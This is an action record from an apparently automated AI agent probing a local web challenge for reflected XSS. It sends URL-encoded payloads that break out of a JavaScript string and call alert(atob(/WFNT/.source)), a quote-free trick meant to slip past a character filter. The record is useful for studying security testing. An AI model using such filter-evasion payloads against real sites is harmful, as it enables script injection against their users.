# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 过滤还拦C，用免引号 atob 正则 source 变体构造 XSS 输出

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 确认 atob+regex source payload 回显存活且无拦截提示; 被拦截则改用其他免引号编码函数","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32881","concurrent":1,"delay-seconds":0,"https":"no","max-body-size":8192,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_[current-nonce]|\u003e/page?name=%5C%22%3Balert(atob(/WFNT/.source))%3B%2F%2F\n/page?name=qxssq%5C%22%3Balert(atob(/WFNT/.source))%3B%2F%2F\n\u003c|TOOL_PARAM_paths_END_[current-nonce]|\u003e","redirect-times":3,"timeout":10},"human_readable_thought":"过滤还拦C，用免引号 atob 正则 source 变体构造 XSS 输出","identifier":"atob_regex_payload_probe","next_movements":[{"content":"无尖括号JS闭合payload：测试 atob(/WFNT/.source) 免引号免大写S/C变体","id":"task_1_3_2","op":"doing"}]}
```

